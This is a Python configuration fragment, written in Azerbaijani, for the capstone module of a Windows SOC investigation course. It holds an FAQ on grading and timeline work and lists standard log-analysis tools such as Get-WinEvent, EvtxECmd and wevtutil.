      "Öz şablonunuz və logging boşluqlarının siyahısı.",
      ("Şablon hazırdır", "Timeline UTC ilə yazıldı", "Boşluqlar qeyd olundu")),
)

FAQ = (
    ("Capstone-u keçmək üçün nə lazımdır?",
     "Dərslərin yoxlamaları, lab (10 tapşırıq), SOC ssenarisi və insident hesabatı (rubrika balı 70+). Sertifikat üçün bütün Windows modulları və məcburi real-alət tapşırıqları da lazımdır."),
    ("Hesabat keçmədi, nə etməliyəm?",
     "Rubrika hər bölmə üçün çatışmayan faktları göstərir. Düzəldib yenidən təqdim edin; model hesabat keçdikdən sonra (və ya bir neçə cəhddən sonra) açılır."),
    ("Rubrika süni intellektdir?",
     "Xeyr. Bu, serverdə işləyən qayda əsaslı yoxlamadır: faktların, IOC-ların, MITRE ID-lərinin və strukturun olmasını yoxlayır. Yazı keyfiyyətini qiymətləndirmir."),
    ("Event Viewer-də 346 hadisə var. Haradan başlayım?",
     "Bir açar hadisədən (məs. Sysmon 3 → 203.0.113.77 və ya 4688 WINWORD → powershell) başlayın və PID/Logon ID ilə pivot edin. Filtr: Event IDs, istifadəçi, mətn."),
    ("Hesabatda Bakı vaxtı yazsam?",
     "Rubrika UTC vaxtlarını gözləyir; Bakı vaxtı (UTC+4) timeline-da açar hadisələri tapmayacaq. Event Viewer-də \"Show times in UTC\" seçin."),
    ("Bu ssenari real hücumdurmu?",
     "Xeyr. Bütün hostlar, hesablar, domenlər (.example) və IP-lər (sənədləşdirmə diapazonları) sintetikdir."),
)

MODULE = TrackModule(
    key="win-capstone", num=10, category="capstone",
    title="Windows SOC Capstone", title_az="Windows SOC Capstone", icon="🏁",
    summary="WS-FIN-07-nin bütün logları (346 hadisə): ilkin girişdən log silinməsinə qədər tam araşdırma, zaman xətti, əhatə, IOC və MITRE, severity, cavab tədbirləri və 10 bölməlik insident hesabatı.",
    lessons=LESSONS, faq=FAQ, lab=LAB, soc=SOC, ext=EXT, report=REPORT_SPEC, events=WS_FIN_07_CAPSTONE,
    real_tools=(
        ("PowerShell", "Get-WinEvent ... | Export-Csv timeline.csv", "UTC zaman xətti"),
        ("EvtxECmd / Timeline Explorer", "EvtxECmd.exe -f Security.evtx --csv out", "Logların cədvəl analizi"),
        ("wevtutil", "wevtutil epl Security Security.evtx", "Logların ixracı (sübut)"),
    ),
    platform=(("Investigations", "/investigations"), ("SOC Reports", "/reports"), ("MITRE ATT&CK", "/mitre")),
)
